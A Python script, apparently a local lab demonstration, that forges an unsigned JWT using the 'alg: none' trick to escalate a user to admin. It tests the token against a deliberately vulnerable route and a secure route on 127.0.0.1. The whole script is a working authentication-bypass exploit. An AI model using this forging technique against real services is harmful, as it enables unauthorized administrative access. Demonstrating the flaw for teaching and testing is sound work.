import base64
import json
import requests

LOGIN_URL = "http://127.0.0.1:5000/login"
TARGET_URL = "http://127.0.0.1:5000/admin-vulnerable"

def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

response = requests.post(LOGIN_URL, json={"username": "yacin", "password": "pass123"})
legit_token = response.json()["token"]
print("Legit token (role=user):", legit_token)

header = {"alg": "none", "typ": "JWT"}
payload = {"username": "yacin", "role": "admin"}

header_b64 = b64url_encode(json.dumps(header).encode())
payload_b64 = b64url_encode(json.dumps(payload).encode())

forged_token = f"{header_b64}.{payload_b64}."
print("Forged token (role=admin, no signature):", forged_token)

attack_response = requests.get(TARGET_URL, headers={"Authorization": f"Bearer {forged_token}"})
print("Status code:", attack_response.status_code)
print("Raw response:", attack_response.text)

print("\n--- Testing same forged token against the SECURE route ---")
secure_response = requests.get("http://127.0.0.1:5000/admin", headers={"Authorization": f"Bearer {forged_token}"})
print("Status code:", secure_response.status_code)
print("Raw response:", secure_response.text)